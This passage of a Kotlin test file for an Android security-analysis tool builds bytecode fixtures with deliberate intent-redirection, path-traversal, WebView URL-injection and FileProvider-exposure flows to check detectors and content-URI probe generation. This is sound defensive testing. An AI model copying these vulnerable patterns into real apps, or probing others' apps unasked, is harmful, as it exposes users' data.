        val setProp = ImmutableMethodReference(
            "Ljava/net/HttpURLConnection;", "setRequestProperty",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "V"
        )

        val instructions = listOf(
            // Connection 1: GET https://cdn.example.com/asset + If-None-Match
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/net/URL;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("https://cdn.example.com/asset")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, urlInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, openConn),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 0, ImmutableTypeReference("Ljava/net/HttpURLConnection;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("GET")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 2, 0, 0, 0, setMethod),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("If-None-Match")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("etag1")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 2, 3, 0, 0, setProp),
            // Connection 2: PUT https://upload.example.com/file + X-Upload-Token
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 4, ImmutableTypeReference("Ljava/net/URL;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("https://upload.example.com/file")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 4, 5, 0, 0, 0, urlInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, openConn),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 4, ImmutableTypeReference("Ljava/net/HttpURLConnection;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("PUT")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 2, 0, 0, 0, setMethod),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("X-Upload-Token")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("up_123")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 2, 3, 0, 0, setProp),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val extractor = UrlExtractor(testEngine())
        extractor.processHttpUrlConnectionCalls(instructions, cfg, cfg.computeStringRegisters(), "Lcom/example/Conn;")
        val byUrl = extractor.getResults().associateBy { it.fullUrl }

        val cdn = byUrl["https://cdn.example.com/asset"]!!
        assertThat(cdn.httpMethod).isEqualTo("GET")
        assertThat(cdn.hasBody).isFalse()
        assertThat(cdn.headerParams).containsExactly("If-None-Match")

        val up = byUrl["https://upload.example.com/file"]!!
        assertThat(up.httpMethod).isEqualTo("PUT")
        assertThat(up.hasBody).isTrue()
        assertThat(up.headerParams).containsExactly("X-Upload-Token")
    }

    @Test
    fun `MethodCFG computeClassRegisters and computeParamRegisters handle merges and CHECK_CAST`() {
        val instructions = listOf(
            // idx 0 (addr 0, 2u): const-class v0, Lpkg/Shared;
            ImmutableInstruction21c(Opcode.CONST_CLASS, 0, ImmutableTypeReference("Lpkg/Shared;")),
            // idx 1 (addr 2, 1u): const/4 v3, 0
            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
            // idx 2 (addr 3, 2u): if-eqz v3, +5 -> addr 8 (idx 5)
            ImmutableInstruction21t(Opcode.IF_EQZ, 3, 5),
            // idx 3 (addr 5, 2u): const-class v1, Lpkg/BranchA;
            ImmutableInstruction21c(Opcode.CONST_CLASS, 1, ImmutableTypeReference("Lpkg/BranchA;")),
            // idx 4 (addr 7, 1u): goto +3 -> addr 10 (idx 6)
            ImmutableInstruction10t(Opcode.GOTO, 3),
            // idx 5 (addr 8, 2u): const-class v1, Lpkg/BranchB;
            ImmutableInstruction21c(Opcode.CONST_CLASS, 1, ImmutableTypeReference("Lpkg/BranchB;")),
            // idx 6 (addr 10, 2u): check-cast v0, Ljava/lang/Class;
            ImmutableInstruction21c(Opcode.CHECK_CAST, 0, ImmutableTypeReference("Ljava/lang/Class;")),
            // idx 7 (addr 12, 1u): move-object v2, v0
            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 2, 0),
            // idx 8 (addr 13, 1u): return-void
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val classes = cfg.computeClassRegisters()
        assertThat(classes[8]).containsEntry(0, "Lpkg/Shared;")
        assertThat(classes[8]).containsEntry(2, "Lpkg/Shared;")
        assertThat(classes[8]).doesNotContainKey(1)

        val params = cfg.computeParamRegisters(mapOf(4 to 1, 1 to 2))
        assertThat(params[8]).containsEntry(4, 1)
        assertThat(params[8]).doesNotContainKey(1) // overwritten by const-class on both branches
    }

    // ==================== SecurityPatternDetector (Real Register Taint) ====================

    @Test
    fun `SecurityPatternDetector flags true Intent redirection taint flow`() {
        val getParcelable = ImmutableMethodReference(
            "Landroid/content/Intent;", "getParcelableExtra",
            listOf("Ljava/lang/String;"), "Landroid/os/Parcelable;"
        )
        val startActivity = ImmutableMethodReference(
            "Landroid/app/Activity;", "startActivity",
            listOf("Landroid/content/Intent;"), "V"
        )
        val instructions = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("next_intent")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, getParcelable),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 3, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 4, 3),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 4, 0, 0, 0, startActivity),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val detector = SecurityPatternDetector(testEngine())
        detector.processMethod("Lcom/example/RedirectActivity;", "onCreate", instructions, isProvider = false)
        val warnings = detector.getResults()
        assertThat(warnings.map { it.category }).containsExactly("INTENT_REDIRECTION")
    }

    @Test
    fun `SecurityPatternDetector ignores unrelated getParcelableExtra and startActivity`() {
        val getParcelable = ImmutableMethodReference(
            "Landroid/content/Intent;", "getParcelableExtra",
            listOf("Ljava/lang/String;"), "Landroid/os/Parcelable;"
        )
        val intentInit = ImmutableMethodReference(
            "Landroid/content/Intent;", "<init>",
            listOf("Ljava/lang/String;"), "V"
        )
        val startActivity = ImmutableMethodReference(
            "Landroid/app/Activity;", "startActivity",
            listOf("Landroid/content/Intent;"), "V"
        )
        // v3 holds a Uri parcelable; startActivity launches a totally separate Intent in v5!
        val instructions = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("extra_uri")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, getParcelable),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 3, ImmutableTypeReference("Landroid/net/Uri;")),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 5, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 6, ImmutableStringReference("android.intent.action.VIEW")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 5, 6, 0, 0, 0, intentInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 5, 0, 0, 0, startActivity),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val detector = SecurityPatternDetector(testEngine())
        detector.processMethod("Lcom/example/SafeActivity;", "onCreate", instructions, isProvider = false)
        assertThat(detector.getResults()).isEmpty()
    }

    @Test
    fun `SecurityPatternDetector kills Intent redirection when destination is pinned and ignores non-Intent Bundles`() {
        val getParcelable = ImmutableMethodReference(
            "Landroid/content/Intent;", "getParcelableExtra",
            listOf("Ljava/lang/String;"), "Landroid/os/Parcelable;"
        )
        val setPackage = ImmutableMethodReference(
            "Landroid/content/Intent;", "setPackage",
            listOf("Ljava/lang/String;"), "Landroid/content/Intent;"
        )
        val bundleGetParcelable = ImmutableMethodReference(
            "Landroid/os/Bundle;", "getParcelable",
            listOf("Ljava/lang/String;"), "Landroid/os/Parcelable;"
        )
        val startActivity = ImmutableMethodReference(
            "Landroid/app/Activity;", "startActivity",
            listOf("Landroid/content/Intent;"), "V"
        )

        // 1. Pinned via setPackage("com.example.app") -> SAFE
        val pinned = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("next_intent")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, getParcelable),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 3, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("com.example.app")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 4, 0, 0, 0, setPackage),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 3, 0, 0, 0, startActivity),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        // 2. savedInstanceState.getParcelable(...) (not from Intent.getExtras()) -> SAFE
        val fromSavedState = listOf(
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("saved_intent")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 2, 0, 0, 0, bundleGetParcelable),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction21c(Opcode.CHECK_CAST, 3, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 3, 0, 0, 0, startActivity),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val detector = SecurityPatternDetector(testEngine())
        detector.processMethod("Lcom/example/SafeAct;", "pinned", pinned, isProvider = false)
        detector.processMethod("Lcom/example/SafeAct;", "savedState", fromSavedState, isProvider = false)
        assertThat(detector.getResults()).isEmpty()
    }

    @Test
    fun `SecurityPatternDetector enforces two-stage Path Traversal with canonical-path sanitization kill`() {
        val getLastSegment = ImmutableMethodReference(
            "Landroid/net/Uri;", "getLastPathSegment", emptyList(), "Ljava/lang/String;"
        )
        val parseLong = ImmutableMethodReference(
            "Ljava/lang/Long;", "parseLong", listOf("Ljava/lang/String;"), "J"
        )
        val fileInit = ImmutableMethodReference(
            "Ljava/io/File;", "<init>", listOf("Ljava/io/File;", "Ljava/lang/String;"), "V"
        )
        val getCanonPath = ImmutableMethodReference(
            "Ljava/io/File;", "getCanonicalPath", emptyList(), "Ljava/lang/String;"
        )
        val strStartsWith = ImmutableMethodReference(
            "Ljava/lang/String;", "startsWith", listOf("Ljava/lang/String;"), "Z"
        )
        val pfdOpen = ImmutableMethodReference(
            "Landroid/os/ParcelFileDescriptor;", "open",
            listOf("Ljava/io/File;", "I"), "Landroid/os/ParcelFileDescriptor;"
        )

        // 1. Vulnerable: Uri.getLastPathSegment() -> File(dir, seg) -> ParcelFileDescriptor.open(file, mode)
        val vulnerable = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getLastSegment),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/io/File;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 3, 0, 2, 0, 0, fileInit),
            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 3, 4, 0, 0, 0, pfdOpen),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val vulnDetector = SecurityPatternDetector(testEngine())
        vulnDetector.processMethod("Lcom/example/VulnProvider;", "openFile", vulnerable, isProvider = true)
        assertThat(vulnDetector.getResults().map { it.category }).containsExactly("PATH_TRAVERSAL_OPEN")

        // 2. Sanitized (Termux pattern): File(dir, seg) -> file.getCanonicalPath().startsWith("/safe") -> ParcelFileDescriptor.open(file, mode) -> SAFE
        val canonicalized = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getLastSegment),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/io/File;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 3, 0, 2, 0, 0, fileInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getCanonPath),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
            ImmutableInstruction21c(Opcode.CONST_STRING, 6, ImmutableStringReference("/safe/root")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 6, 0, 0, 0, strStartsWith),
            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 3, 4, 0, 0, 0, pfdOpen),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val canonDetector = SecurityPatternDetector(testEngine())
        canonDetector.processMethod("Lcom/example/CanonProvider;", "openFile", canonicalized, isProvider = true)
        assertThat(canonDetector.getResults()).isEmpty()

        // 3. Safe numeric parse + static File -> SAFE
        val safe = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getLastSegment),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 2, 0, 0, 0, 0, parseLong),
            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("db.sqlite")),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/io/File;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 3, 0, 4, 0, 0, fileInit),
            ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 3, 5, 0, 0, 0, pfdOpen),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val safeDetector = SecurityPatternDetector(testEngine())
        safeDetector.processMethod("Lcom/example/SafeProvider;", "openFile", safe, isProvider = true)
        assertThat(safeDetector.getResults()).isEmpty()
    }

    @Test
    fun `SecurityPatternDetector detects WebView URL injection and suppresses host-allowlisted flows`() {
        val getData = ImmutableMethodReference("Landroid/content/Intent;", "getData", emptyList(), "Landroid/net/Uri;")
        val uriToString = ImmutableMethodReference("Landroid/net/Uri;", "toString", emptyList(), "Ljava/lang/String;")
        val uriGetHost = ImmutableMethodReference("Landroid/net/Uri;", "getHost", emptyList(), "Ljava/lang/String;")
        val strEquals = ImmutableMethodReference("Ljava/lang/String;", "equals", listOf("Ljava/lang/Object;"), "Z")
        val loadUrl = ImmutableMethodReference("Landroid/webkit/WebView;", "loadUrl", listOf("Ljava/lang/String;"), "V")

        // 1. Unvalidated Intent.getData().toString() -> WebView.loadUrl() -> WEBVIEW_URL_INJECTION
        val unvalidated = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getData),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, uriToString),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 3, 0, 0, 0, loadUrl),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val vulnDetector = SecurityPatternDetector(testEngine())
        vulnDetector.processMethod("Lcom/example/WebAct;", "onCreate", unvalidated, isProvider = false)
        assertThat(vulnDetector.getResults().map { it.category }).containsExactly("WEBVIEW_URL_INJECTION")

        // 2. Host-allowlisted: uri.getHost().equals("trusted.example.com") -> SAFE
        val allowlisted = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, getData),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, uriGetHost),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("trusted.example.com")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 5, 0, 0, 0, strEquals),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, uriToString),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 3, 0, 0, 0, loadUrl),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        val safeDetector = SecurityPatternDetector(testEngine())
        safeDetector.processMethod("Lcom/example/SafeWebAct;", "onCreate", allowlisted, isProvider = false)
        assertThat(safeDetector.getResults()).isEmpty()
    }

    // ==================== SecurityAnalyzer ====================

    @Test
    fun `SecurityAnalyzer gates reachability, flags high-risk FileProvider and providers, and detects verified cross-app bypass`() {
        val manifest = ManifestAnalysis(
            packageName = "com.example.app",
            activities = listOf(
                ExportedComponent("com.example.app.PublicActivity", isExported = true, permission = null, intentFilters = emptyList()),
                ExportedComponent("com.example.app.InternalActivity", isExported = false, permission = null, intentFilters = emptyList()),
                ExportedComponent("com.example.app.AdminActivity", isExported = true, permission = "com.example.PERM_ADMIN", intentFilters = emptyList())
            ),
            services = emptyList(),
            receivers = emptyList(),
            providers = listOf(
                ProviderComponent(
                    name = "com.example.app.MultiAuthProvider",
                    authority = "com.example.auth1;com.example.auth2",
                    isExported = true,
                    permission = null,
                    readPermission = null,
                    writePermission = null,
                    grantUriPermissions = true,
                    pathPermissions = emptyList()
                ),
                ProviderComponent(
                    name = "com.example.app.NormalFileProvider",
                    authority = "com.example.fp",
                    isExported = false,
                    permission = null,
                    readPermission = null,
                    writePermission = null,
                    grantUriPermissions = true,
                    pathPermissions = emptyList()
                )
            ),
            customPermissions = listOf("com.example.PERM_ADMIN"),
            customPermissionProtectionLevels = mapOf("com.example.PERM_ADMIN" to "signature")
        )
        val dex = DexAnalysis(
            packageName = "com.example.app",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = listOf(
                // Exported FileProvider + root-path -> CRITICAL EXPORTED_FILE_PROVIDER + MEDIUM FILE_PROVIDER_ROOT_PATH
                FileProviderInfo("com.example.auth2", "root-path", "/", "all"),
                // Normal non-exported FileProvider cache-path -> MUST NOT WARN
                FileProviderInfo("com.example.fp", "cache-path", ".", "cache")
            ),
            rawContentUriStrings = emptyList(),
            webViewBridges = listOf(
                WebViewBridgeInfo("nativeBridge", "Lapp/Bridge;", listOf("exec(String)"), "Lcom/example/app/PublicActivity;", "onCreate")
            )
        )

        val patterns = listOf(
            // Non-exported InternalActivity INTENT_REDIRECTION -> MUST BE SUPPRESSED (like PhoenixService)
            SecurityPatternDetector.DetectedPattern("INTENT_REDIRECTION", "getParcelableExtra -> startActivity", "Lcom/example/app/InternalActivity;", "onCreate"),
            // Exported PublicActivity WEBVIEW_URL_INJECTION with @JavascriptInterface bridge -> CRITICAL
            SecurityPatternDetector.DetectedPattern("WEBVIEW_URL_INJECTION", "Intent data -> WebView.loadUrl()", "Lcom/example/app/PublicActivity;", "onCreate")
        )

        val singleAppWarnings = SecurityAnalyzer().analyze(
            manifest = manifest,
            dex = dex,
            dexPatterns = patterns,
            jsEnabledClasses = setOf("Lcom/example/app/PublicActivity;")
        )
        val categories = singleAppWarnings.map { "${it.severity}:${it.category}" }
        assertThat(categories).containsExactly(
            "CRITICAL:EXPORTED_FILE_PROVIDER",
            "CRITICAL:WEBVIEW_URL_INJECTION",
            "HIGH:UNPROTECTED_PROVIDER",
            "MEDIUM:FILE_PROVIDER_ROOT_PATH"
        )

        // Cross-app: external app holds signature PERM_ADMIN and exposes unprotected EntryActivity calling AdminActivity
        val other = CrossAppSummary(
            packageName = "com.other.app",
            appName = "OtherApp",
            requestedPermissions = listOf("com.example.PERM_ADMIN"),
            outgoingIntents = listOf(
                com.droidprobe.app.data.model.CrossAppOutgoingIntent(
                    sourceClass = "Lcom/other/app/EntryActivity;",
                    sourceExportedComponent = "com.other.app.EntryActivity",
                    launchMethod = "startActivity",
                    targetPackage = "com.example.app",
                    targetComponent = "com.example.app.AdminActivity",
                    carriesIncomingData = true
                )
            ),
            providerAccesses = listOf(
                com.droidprobe.app.data.model.CrossAppProviderAccess(
                    authority = "com.example.auth2",
                    operation = "query",
                    sourceClass = "Lcom/other/app/Reader;"
                )
            )
        )
        val crossResult = SecurityAnalyzer().analyzeCrossApp(manifest, dex, listOf(other))
        assertThat(crossResult.warnings.map { "${it.severity}:${it.category}" })
            .containsExactly("CRITICAL:CROSS_APP_PERMISSION_BYPASS")
        assertThat(crossResult.ipcLinks.map { it.direction })
            .containsExactly("INBOUND_INTENT", "INBOUND_PROVIDER")

        // Negative cross-app: external app WITHOUT PERM_ADMIN must NOT trigger CROSS_APP_PERMISSION_BYPASS
        val unprivilegedOther = other.copy(requestedPermissions = emptyList())
        val noBypassResult = SecurityAnalyzer().analyzeCrossApp(manifest, dex, listOf(unprivilegedOther))
        assertThat(noBypassResult.warnings).isEmpty()
        assertThat(noBypassResult.ipcLinks).hasSize(2)
    }

    // ==================== FileProviderViewModel ====================

    @Test
    fun `FileProviderViewModel matches code refs by storageRootHint and strips subdir prefix`() {
        val infos = listOf(
            FileProviderInfo("com.ex.fp", "files-path", ".", "my_files"),
            FileProviderInfo("com.ex.fp", "cache-path", "export/", "exports"),
            FileProviderInfo("com.ex.fp", "cache-path", "tmp/", "temp"),
            FileProviderInfo("com.ex.fp", "code-reference", "", "report.pdf", filePath = "report.pdf", storageRootHint = "files-path"),
            FileProviderInfo("com.ex.fp", "code-reference", "", "data.csv", filePath = "export/data.csv", storageRootHint = "cache-path")
        )

        val paths = FileProviderViewModel.buildProbablePaths(infos)
        val uris = paths.map { it.uri }
        assertThat(uris).contains("content://com.ex.fp/my_files/report.pdf")
        assertThat(uris).contains("content://com.ex.fp/exports/data.csv")
        // Must NOT produce Cartesian cross-root garbage
        assertThat(uris).doesNotContain("content://com.ex.fp/exports/report.pdf")
        assertThat(uris).doesNotContain("content://com.ex.fp/temp/report.pdf")
        assertThat(uris).doesNotContain("content://com.ex.fp/my_files/export/data.csv")
        assertThat(uris).doesNotContain("content://com.ex.fp/temp/export/data.csv")
        // Unused root "temp" remains available as a root-only probe target
        assertThat(uris).contains("content://com.ex.fp/temp/")
    }

    // ==================== ApiSpecFetcher ====================

    @Test
    fun `ApiSpecFetcher synthesizeFromEndpoints handles dynamic Url and avoids servicePath doubling`() {
        val fetcher = ApiSpecFetcher()
        val endpoints = listOf(
            ApiEndpoint(
                fullUrl = "https://api.example.com/v1/users/{id}",
                baseUrl = "https://api.example.com",
                path = "/v1/users/{id}",
                httpMethod = "GET",
                sourceClass = "Lcom/example/UserApi;",
                sourceType = "retrofit",
                pathParams = listOf("id"),
                queryParams = listOf("expand"),
                headerParams = listOf("X-Client-Version")
            ),
            ApiEndpoint(
                fullUrl = "https://api.example.com/v1/users/list",
                baseUrl = "https://api.example.com",
                path = "/v1/users/list",
                httpMethod = "GET",
                sourceClass = "Lcom/example/UserApi;",
                sourceType = "retrofit"
            ),
            ApiEndpoint(
                fullUrl = "https://api.example.com",
                baseUrl = "https://api.example.com",
                path = "",
                httpMethod = "GET",
                sourceClass = "Lcom/example/UserApi;",
                sourceType = "retrofit",
                methodName = "fetchResource",
                isDynamicUrl = true
            )
        )

        val doc = fetcher.synthesizeFromEndpoints("https://api.example.com", endpoints)
        assertThat(doc).isNotNull()
        assertThat(doc!!.servicePath).isEqualTo("/")
        assertThat(doc.resources).containsKey("dynamic")
        assertThat(doc.resources["dynamic"]!!.methods).containsKey("GET @Url fetchResource")

        val userMethod = doc.resources.values.flatMap { it.methods.values }
            .first { it.path == "/v1/users/{id}" }

        // Non-Google API with apiKey: must use Authorization: Bearer and NOT leak ?key= in URL
        val nonGoogleSpec = fetcher.buildRequestSpec(
            rootUrl = doc.rootUrl,
            servicePath = doc.servicePath,
            method = userMethod,
            params = mapOf(
                "id" to "42",
                "expand" to "profile",
                "X-Client-Version" to "2.0"
            ),
            apiKey = "tok_live_123"
        )
        assertThat(nonGoogleSpec.url).isEqualTo("https://api.example.com/v1/users/42?expand=profile")
        assertThat(nonGoogleSpec.url).doesNotContain("key=")
        assertThat(nonGoogleSpec.url).doesNotContain("X-Client-Version")
        assertThat(nonGoogleSpec.headers).containsEntry("X-Client-Version", "2.0")
        assertThat(nonGoogleSpec.headers).containsEntry("Authorization", "Bearer tok_live_123")

        // Google API with apiKey: sends both ?key= and X-Goog-Api-Key
        val googleSpec = fetcher.buildRequestSpec(
            rootUrl = "https://maps.googleapis.com",
            servicePath = "/maps/api",
            method = DiscoveryMethod(
                id = "geocode",
                httpMethod = "GET",
                path = "geocode/json",
                description = "",
                parameters = emptyMap(),
                parameterOrder = emptyList(),
                scopes = emptyList()
            ),
            params = emptyMap(),
            apiKey = "AIzaTestKey"
        )
        assertThat(googleSpec.url).isEqualTo("https://maps.googleapis.com/maps/api/geocode/json?key=AIzaTestKey")
        assertThat(googleSpec.headers).containsEntry("X-Goog-Api-Key", "AIzaTestKey")
        assertThat(googleSpec.headers).doesNotContainKey("Authorization")

        // Even if a remote doc provides a matching servicePath prefix, buildRequestSpec must not double it
        val nonDoubled = fetcher.buildRequestSpec(
            rootUrl = "https://api.example.com",
            servicePath = "/v1/",
            method = DiscoveryMethod(
                id = "m1",
                httpMethod = "GET",
                path = "/v1/users/{id}",
                description = "",
                parameters = mapOf(
                    "id" to DiscoveryParameter("id", "string", "path", true, "", null, emptyList())
                ),
                parameterOrder = listOf("id"),
                scopes = emptyList()
            ),
            params = mapOf("id" to "99"),
            apiKey = null
        )
        assertThat(nonDoubled.url).isEqualTo("https://api.example.com/v1/users/99")
    }

    // ==================== BinaryManifestParser on testapp.apk ====================

    @Test
    fun `BinaryManifestParser extracts filters, aliasTargets, and FileProvider metadata from testapp`() {
        val stream = javaClass.getResourceAsStream("/testapp.apk")
            ?: error("testapp.apk missing from test resources")
        val tmp = File.createTempFile("testapp-manifest", ".apk")
        tmp.deleteOnExit()
        stream.use { input -> tmp.outputStream().use { input.copyTo(it) } }

        val parsed = BinaryManifestParser().parseFromApk(tmp.absolutePath)
        assertThat(parsed.filters).isNotEmpty()
        assertThat(parsed.aliasTargets).isNotEmpty()
        assertThat(parsed.providerFilePaths).isNotEmpty()
        assertThat(parsed.providerFilePaths.any { it.resolvedZipPath != null }).isTrue()
    }

    // ==================== Reusable CFG Object-ID Tracking & Extractor Scoping ====================

    @Test
    fun `MethodCFG computeObjectIds tracks allocations aliases CHECK_CAST and branch merges`() {
        val fluentRef = ImmutableMethodReference("Lpkg/Builder;", "step", emptyList(), "Lpkg/Builder;")
        val fieldRef = ImmutableFieldReference("Lpkg/Holder;", "cached", "Lpkg/Builder;")

        val instructions = listOf(
            // idx 0 (addr 0, 1u): if-eqz v5, +5 -> addr 5 (idx 3)
            ImmutableInstruction21t(Opcode.IF_EQZ, 5, 5),
            // idx 1 (addr 2, 2u): new-instance v0, Lpkg/Builder; (ID = 1)
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lpkg/Builder;")),
            // idx 2 (addr 4, 1u): goto +3 -> addr 7 (idx 4)
            ImmutableInstruction10t(Opcode.GOTO, 3),
            // idx 3 (addr 5, 2u): iget-object v0, v6, Lpkg/Holder;->cached:Lpkg/Builder; (ID = 3)
            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 6, fieldRef),
            // idx 4 (addr 7, 1u): move-object v1, v0 -> {1, 3}
            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 1, 0),
            // idx 5 (addr 8, 2u): check-cast v1, Lpkg/Builder; (preserves {1, 3})
            ImmutableInstruction21c(Opcode.CHECK_CAST, 1, ImmutableTypeReference("Lpkg/Builder;")),
            // idx 6 (addr 10, 3u): invoke-virtual {v1}, Lpkg/Builder;->step()Lpkg/Builder;
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, fluentRef),
            // idx 7 (addr 13, 1u): move-result-object v2 -> {1, 3} via resolveCallResult
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            // idx 8 (addr 14, 1u): return-void
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val cfg = MethodCFG(instructions)
        val objs = cfg.computeObjectIds(
            initialSeedRegs = setOf(7),
            allocateUnknownCallResults = true,
            resolveCallResult = { _, prev, prevRef, pre ->
                if (prevRef.returnType == prevRef.definingClass) {
                    DexUtils.getArgReg(prev, 0)?.let { pre[it] }
                } else null
            }
